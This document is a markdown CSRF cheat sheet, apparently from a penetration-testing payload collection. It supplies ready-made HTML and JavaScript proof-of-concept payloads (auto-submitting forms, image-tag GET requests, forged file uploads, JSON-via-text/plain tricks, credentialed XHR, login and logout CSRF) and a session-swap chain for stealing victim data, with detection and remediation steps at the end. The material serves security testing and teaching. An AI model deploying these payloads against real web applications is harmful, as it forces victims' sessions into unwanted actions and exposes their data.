# Cross-Site Request Forgery (CSRF) Overview

CSRF forces authenticated user to execute unwanted state-changing actions on web application using victim's existing session cookies.

## Attack Surface

- Any state-changing endpoint (POST, PUT, DELETE) without CSRF token validation
- Endpoints relying solely on cookies for authentication
- APIs accepting `text/plain` or `application/x-www-form-urlencoded` (simple requests that don't trigger CORS preflight)

## Key Techniques

### HTML GET - No User Interaction

```html
<img src="http://www.example.com/api/setusername?username=CSRFd">
```

### HTML POST - Auto-Submit

```html
<form id="autosubmit" action="http://www.example.com/api/setusername" enctype="text/plain" method="POST">
  <input name="username" type="hidden" value="CSRFd" />
</form>
<script>document.getElementById("autosubmit").submit();</script>
```

### HTML POST - Multipart File Upload

```html
<script>
function launch(){
    const dT = new DataTransfer();
    const file = new File(["CSRF-filecontent"], "CSRF-filename");
    dT.items.add(file);
    document.xss[0].files = dT.files;
    document.xss.submit()
}
</script>
<form style="display:none" name="xss" method="post" action="<target>" enctype="multipart/form-data">
  <input id="file" type="file" name="file"/>
</form>
<button onclick="launch()">Submit Request</button>
```

### JSON POST - Simple Request (No Preflight)

```html
<form id="CSRF_POC" action="www.example.com/api/setrole" enctype="text/plain" method="POST">
  <input type="hidden" name='{"role":admin, "other":"' value='"}' />
</form>
<script>document.getElementById("CSRF_POC").submit();</script>
```

This sends: `{"role":admin,"other":"="}`

### JSON POST - Complex Request (With Preflight)

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open("POST", "http://www.example.com/api/setrole");
xhr.withCredentials = true;
xhr.setRequestHeader("Content-Type", "application/json;charset=UTF-8");
xhr.send('{"role":admin}');
</script>
```

**Note:** Triggers CORS preflight. Only works if server allows origin.

### Login CSRF / Logout CSRF

**Logout CSRF:**

```html
<img src="https://target.com/api/logout" style="display:none">
```

**Login CSRF:**

```html
<form id="login-csrf" action="https://target.com/api/login" method="POST">
    <input name="username" value="attacker@evil.com">
    <input name="password" value="attackerpassword">
</form>
<script>document.getElementById("login-csrf").submit();</script>
```

**Session swap chain pattern:**

1. Pre-load sensitive data in iframe while victim is authenticated
2. Logout CSRF → Login CSRF into attacker's account
3. Exploit features that require attacker's session
4. Pre-loaded iframe still contains victim's data from step 1
5. XSS or same-origin access reads victim data from pre-loaded iframe

## Tools

| Tool | Description |
|------|-------------|
| [0xInfection/XSRFProbe](https://github.com/0xInfection/XSRFProbe) | CSRF audit and exploitation toolkit |

## Detection Methodology

1. Identify state-changing endpoints
2. Check for CSRF token presence and validation
3. Test if token validation depends on request method (GET vs POST)
4. Test if token validation depends on token being present at all
5. Test if token is tied to user session
6. Check Referer header validation (present vs absent)
7. Test SameSite cookie attribute behavior

## Remediation

- Implement anti-CSRF tokens (synchronizer token pattern)
- Tie tokens to user sessions
- Set `SameSite=Strict` or `SameSite=Lax` on session cookies
- Validate `Origin` and `Referer` headers
- Require re-authentication for sensitive operations

## References

- [Cross-Site Request Forgery (CSRF) - OWASP - April 19, 2024](https://www.owasp.org/index.php/Cross-Site_Request_Forgery_(CSRF))
- [Cross-Site Request Forgery Cheat Sheet - Alex Lauerman - April 3, 2016](https://trustfoundry.net/cross-site-request-forgery-cheat-sheet/)
- [Hacking Facebook accounts using CSRF in Oculus-Facebook integration - Josip Franjkovic - January 15, 2018](https://www.josipfranjkovic.com/blog/hacking-facebook-oculus-integration-csrf)
